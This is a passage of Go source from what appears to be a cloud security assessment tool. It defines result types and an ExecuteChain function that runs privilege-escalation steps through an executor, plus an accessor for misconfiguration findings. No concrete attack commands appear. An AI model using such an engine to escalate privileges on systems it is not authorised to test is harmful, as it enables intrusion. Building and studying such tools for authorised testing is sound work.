	trimmed := strings.TrimSpace(string(out))
	if trimmed == "" || trimmed == "[]" || trimmed == "{}" {
		return nil
	}
	return out
}

// ChainStepResult captures the real outcome of a single escalation step.
type ChainStepResult struct {
	Step     PrivescStep `json:"step"`
	Status   string      `json:"status"` // running, completed, failed, skipped
	Output   string      `json:"output"`
	ExitCode int         `json:"exit_code"`
	Error    string      `json:"error,omitempty"`
}

// ChainExecution is the result of running a full escalation chain through an
// executor. Success is true only when every step completed with exit code 0.
type ChainExecution struct {
	Chain     PrivescChain      `json:"chain"`
	Steps     []ChainStepResult `json:"steps"`
	Success   bool              `json:"success"`
	TotalTime time.Duration     `json:"total_time"`
}

// ExecuteChain runs each step's command through exec and reports the real
// output, exit code and status. It stops at the first failing step and marks
// the remaining steps as skipped, since later steps depend on earlier ones.
func (e *CloudEngine) ExecuteChain(ctx context.Context, chain PrivescChain, exec execx.Executor) (*ChainExecution, error) {
	if len(chain.Steps) == 0 {
		return nil, fmt.Errorf("empty escalation chain")
	}
	if exec == nil {
		return nil, fmt.Errorf("no executor configured")
	}

	start := time.Now()
	res := &ChainExecution{Chain: chain}
	success := true

	for i, step := range chain.Steps {
		sr := ChainStepResult{Step: step, Status: "running"}
		if strings.TrimSpace(step.Command) == "" {
			sr.Status = "skipped"
			sr.Error = "step has no command"
			res.Steps = append(res.Steps, sr)
			success = false
			break
		}

		out, code, err := exec.Execute(ctx, step.Command)
		sr.Output = out
		sr.ExitCode = code
		switch {
		case err != nil:
			sr.Status = "failed"
			sr.Error = err.Error()
		case code == 0:
			sr.Status = "completed"
		default:
			sr.Status = "failed"
			sr.Error = fmt.Sprintf("exit code %d", code)
		}
		res.Steps = append(res.Steps, sr)

		if sr.Status != "completed" {
			success = false
			for _, rest := range chain.Steps[i+1:] {
				res.Steps = append(res.Steps, ChainStepResult{Step: rest, Status: "skipped", Error: "previous step failed"})
			}
			break
		}
	}

	res.Success = success
	res.TotalTime = time.Since(start)
	return res, nil
}

// GetFindings returns all discovered misconfigurations.
func (e *CloudEngine) GetFindings() []MisconfigFinding {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.findings
}
